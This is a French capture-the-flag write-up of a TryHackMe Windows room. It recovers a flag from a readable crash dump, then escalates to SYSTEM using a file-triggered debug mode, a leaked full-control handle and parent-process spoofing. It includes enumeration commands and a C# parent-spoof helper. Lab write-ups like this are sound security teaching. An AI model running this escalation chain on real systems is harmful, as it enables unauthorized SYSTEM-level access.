# Hand-Me-Down (TryHackMe) — Windows, Reverse Engineering / privesc

> Hostname de la VM : **TBL-JUMP-01**. Code room : `sq4-hand-me-down-t18`.

**User flag : `[REDACTED]`** — thème *crash dumps never forget*
**Root flag : `[REDACTED]`** — thème *a door kept open for you* — livré dans `C:\Users\Public\root.txt`

---

## Scénario & accès
Un prestataire externe a fait tourner son propre logiciel de supervision sur les jump boxes :
- **badr** — capteur ETW maison (Go, ~76 Mo, `C:\badr\badr.exe`, tâche SYSTEM `BadrClient` en *AtStartup*).
- **Timberline Device Health Agent (TDHA)** — service SYSTEM `TimberlineDHS` (`svchost -k TimberlineGroup`, `ServiceDll = core\TimberlineHealthCore.dll`) + un tray `TimberlineHealthTray.exe` dans la session utilisateur.

Le contrat est terminé ; objectif : retrouver ce qu'il a laissé. Accès : **RDP, utilisateur standard non-admin `testuser`**. Contrainte lab stricte : **pas de reboot** (THM n'offre que *Terminate* qui efface le disque) → tout doit être solvable par `testuser` sans redémarrer.

> Indice scénario clé : « the review team tried the local Administrator password → it didn't work → nobody had changed it. » Trompeur (voir § impasses), mais oriente vers *un agent qui touche à la sécurité locale*.

## 0. Setup headless (pilotage RDP sans écran)
```bash
Xvfb :20 & 
xfreerdp3 /v:<ip> /u:testuser /p:'<pw>' /cert:ignore /sec:nla \
          /drive:share,<loot_dir> +clipboard     # \\tsclient\share = canal bidir
# boucle : écrire loot/c.ps1 -> xdotool tape `. \\tsclient\share\c.ps1` -> lire \\tsclient\share\out.txt
```
Le lecteur RDP redirigé sert à déposer scripts et exfiltrer sorties/binaires sans toucher au réseau.

---

## 1. User flag — le crash dump se souvient
Le dossier de config de l'agent est **ACL-denied** à `testuser` (lecture ET écriture) :
```
C:\ProgramData\Timberline Systems\Device Health\config\agent.conf   -> Access denied
```
Mais WER est configuré pour écrire des **dumps complets** dans un dossier **lisible** par `testuser` :
```powershell
reg query "HKLM\SOFTWARE\Microsoft\Windows\Windows Error Reporting\LocalDumps\svchost.exe" /s
#   DumpType  = 0x2   (full memory dump)
#   DumpFolder= C:\ProgramData\Timberline Systems\Device Health\crashdumps
#   DumpCount = 0x32
icacls "...\Device Health\crashdumps"      # testuser : (R)
```
Un dump existant (`svchost.exe.<pid>.dmp`, ~26 Mo) est l'image mémoire du service SYSTEM qui a chargé `TimberlineHealthCore.dll`. La config y est en clair. On l'exfiltre par `\\tsclient\share` et on mine en local :
```bash
strings -n 4        dump.dmp > a      # ASCII
strings -n 4 -e l   dump.dmp > u      # UTF-16LE  <-- les env/strings Windows sont ici
grep -a 'TDHA_' u
#   TDHA_LICENCE_KEY=THM{REDACTED}                       <- USER FLAG
#   TDHA_ASSET_TAG=AAAAAAAAAAAAAAAA...(80 x 'A')         <- cf ci-dessous
#   (+ chemins logs\TDHADEBUG.log et config\agent.conf)
```
Le dump était un **artefact de build** : un `TDHA_ASSET_TAG` de **80 'A'** a provoqué un débordement de buffer sur la pile dans Core.dll → crash `0xc0000409` (STATUS_STACK_BUFFER_OVERRUN). C'est attrapé par `/GS` ⇒ **fail-fast, pas de RCE** (DoS). C'est ce crash de test qui a figé la licence (= user flag) dans un dump lisible. *Crash dumps never forget.*

---

## 2. Root — un handle SYSTEM laissé ouvert
### 2.1 Le piège de thème (et où j'ai perdu un temps fou)
« crash dumps never forget » explique **le user flag**, PAS le root. Toutes ces pistes ont été creusées puis **prouvées impasses** :
- **badr `BadrClient`** : trigger *AtStartup only*, créé après le boot, jamais redéclenchable sans reboot, ACL fermée → **leurre**.
- **Re-miner / provoquer un dump** pour un mot de passe admin : le dump ne contient **que** le user flag ; `agent.conf` complet = seulement `TDHA_LICENCE_KEY` + `TDHA_ASSET_TAG`, aucun champ password/recovery/admin.
- **Rejouer le débordement asset-tag** : non atteignable par `testuser`. L'asset tag vient de `agent.conf` (fermé) ; pas dans le registre/env (`Session Manager\Environment` vide de `TDHA_*`, HKCU idem) ; le **tray ne l'envoie pas** — reverse du tray (`rabin2 -i/-zzz`, r2) : imports IPC = seulement `CreateFileW`/`WriteFile` (pas de RPC/socket/pipe), valeurs **codées en dur** (`TBL-004821`, `unknown-host`, `Healthy`), `GetComputerNameW`, `/debug` = comparaison de ligne de commande. **Le tray est un stub d'affichage.**
- **`SERVICE_USER_DEFINED_CONTROL`** (IU possède `CR`) : `OpenService` en accès trop faible a échoué → non concluant.
- **Pass-the-password Administrator dérivé** (sur l'indice scénario) : `TimberlineHealthCore.dll` est **ACL-denied** (dossier `core\` verrouillé). Le dump expose `NetUserSetInfo`/`SampSetPassword`/`BCryptKeyDerivation` *en tant qu'exports Windows chargés*, mais `PasswordLastSet(Administrator) = J-3 avant l'install de l'agent` → l'agent **ne change pas** le mot de passe. Fausse piste.

**Leçon n°1 : le thème/nom d'un flag décrit l'étape DÉJÀ franchie, pas la suivante.**

### 2.2 Le vrai vecteur
`C:\Temp\TDHA troubleshooting - draft.txt` : *« enable debug logging → the agent loads its support extension and relaunches the tray in support mode… Your Timberline engineer places the debug switch for you. »*

La question n'est pas *quoi charge le debug*, mais **comment il s'active**. Réponse : **la simple EXISTENCE d'un fichier**, dans un dossier où les Users peuvent **ajouter** un fichier :
```powershell
icacls "...\Device Health\logs"
#   BUILTIN\Users:(RX,WD)            <-- WD = add file : on peut créer un fichier
New-Item "C:\ProgramData\Timberline Systems\Device Health\logs\TDHADEBUG.log" -Force
```
~3 s plus tard, le service SYSTEM relance **`TimberlineHealthTray.exe /debug` dans la session de `testuser`** :
```powershell
Get-CimInstance Win32_Process -Filter "Name='TimberlineHealthTray.exe'" | select ProcessId,CommandLine
#   5840  "...\TimberlineHealthTray.exe" /debug      <-- nouveau, en session testuser
```
> Le fichier reste à **0 octet** et l'extension DLL ne se charge jamais dans le tray — ce n'est PAS le vecteur. **Le payoff, c'est le process relancé.**

Ce tray `/debug`, qui **tourne sous `testuser`**, détient un handle **`PROCESS_ALL_ACCESS` (Full control) vers le svchost SYSTEM**. (Visible dans System Informer → onglet Handles, décocher *Hide unnamed handles* → `Type: Process  Name: svchost.exe(<pid SYSTEM>)  Granted: Full control`.) *A door kept open for you.*

### 2.3 Parent-process spoofing (pas besoin de SeImpersonate)
Le vol de token (`CreateProcessWithTokenW`) est fermé : le tray n'a ni `SeImpersonate` ni `SeAssignPrimaryToken`. Mais le **parent-spoof** n'exige que `PROCESS_CREATE_PROCESS` (inclus dans Full control) :
1. `OpenProcess(trayPid, PROCESS_DUP_HANDLE)` ;
2. `NtQuerySystemInformation(SystemExtendedHandleInformation=0x40)` ; pour chaque handle dont `UniqueProcessId==trayPid` : `DuplicateHandle` puis `GetProcessId(dup)==svcPid` → on tient le handle du svchost SYSTEM ;
3. `UpdateProcThreadAttribute(PROC_THREAD_ATTRIBUTE_PARENT_PROCESS=0x20000, &handleSvchost)` + `CreateProcess("cmd.exe", EXTENDED_STARTUPINFO_PRESENT)` → l'enfant **hérite du token primaire SYSTEM du parent**.

### 2.4 Le gotcha décisif (3 essais perdus)
Un svchost de **service vit dans un job object**. L'enfant spoofé rejoint ce job et est **tué au démarrage** : `CreateProcess` rend un PID mais le process meurt instantanément, **0 sortie, aucune erreur**. Symptôme diagnostiqué en spawnant un enfant long (`ping -n 20`) + `Win32_Process GetOwner` → process déjà mort.

**Fix : ajouter `CREATE_BREAKAWAY_FROM_JOB` (0x01000000)** aux `dwCreationFlags` (+ `CREATE_NO_WINDOW`). On utilise `cmd.exe` signé Microsoft → **WDAC/WLDP** (présents sur la box) passent. L'enfant naît en **session 0** : parfait pour de l'I/O fichier.
```
whoami  ->  nt authority\system
dir  C:\Users\Administrator\Desktop            # le fichier s'appelle flag.txt (pas root.txt)
type C:\Users\Administrator\Desktop\flag.txt   # -> THM{REDACTED}
copy C:\Users\Administrator\Desktop\flag.txt   C:\Users\Public\root.txt
```

## Chaîne en une ligne
`logs\TDHADEBUG.log` (switch par **existence** de fichier, `Users:(WD)`) → service SYSTEM relance le tray `/debug` dans ma session avec un **handle Full-control vers le svchost SYSTEM** → `DuplicateHandle` + **parent-spoof** → `CREATE_BREAKAWAY_FROM_JOB` pour survivre au **job du service** → **SYSTEM**.

---

## Helper parent-spoof (C#/PowerShell testé, lancé en `testuser`)
Voir [`scripts/parent_spoof_leaked_handle.ps1`](scripts/parent_spoof_leaked_handle.ps1). Cœur :
```csharp
// FLAGS = EXTENDED_STARTUPINFO_PRESENT | CREATE_BREAKAWAY_FROM_JOB | CREATE_NO_WINDOW
const uint FLAGS = 0x00080000 | 0x01000000 | 0x08000000;
IntPtr tray = OpenProcess(PROCESS_DUP_HANDLE /*0x40*/, false, trayPid);
// NtQuerySystemInformation(0x40) -> pour chaque entrée (SYSTEM_HANDLE_TABLE_ENTRY_INFO_EX) :
//   if (entry.UniqueProcessId == trayPid) {
//       DuplicateHandle(tray, entry.Handle, self, out dup, 0, false, DUPLICATE_SAME_ACCESS /*0x2*/);
//       if (GetProcessId(dup) == svcPid) { found = dup; break; } }
InitializeProcThreadAttributeList(..1..);
UpdateProcThreadAttribute(list, 0, (IntPtr)0x00020000 /*PARENT_PROCESS*/, &found, IntPtr.Size, 0, 0);
CreateProcess(null, "cmd.exe /c C:\\Temp\\sys.bat", 0,0, false, FLAGS, 0, null, ref startupInfoEx, out pi);
```

## Leçons réutilisables (→ skill `privesc` / `htb-playbook` / `mindset`)
1. Le **thème/nom d'un flag explique l'étape franchie, pas la suivante** — ne pas tunneliser.
2. Agent/supervision avec **helper en session user + service SYSTEM** = chercher un **mode debug/support déclenchable par l'utilisateur** (switch fichier dans un dossier `Users:(WD)`, control code) qui relance le helper ou relâche la sécurité, puis **inspecter les handles du helper** (il tourne sous notre user) pour un **handle SYSTEM fuité**.
3. **Tester l'hypothèse pas chère d'abord** (créer le fichier switch coûte 2 s) avant de conclure « admin-gated ».
4. **Parent-spoof** = privesc sans SeImpersonate ; **svchost de service = job object** → `CREATE_BREAKAWAY_FROM_JOB` obligatoire, sinon l'enfant meurt silencieusement. Binaire signé (cmd/powershell) pour passer WDAC.
5. Énumérer tôt côté Windows priv-user : dossiers d'app inscriptibles par Users, handles de nos propres process, **SDDL des services** (`accesschk -c` : `IU`/`SU` ont-ils `WP`/`CR` ?) — **avant** tout reverse engineering lourd.
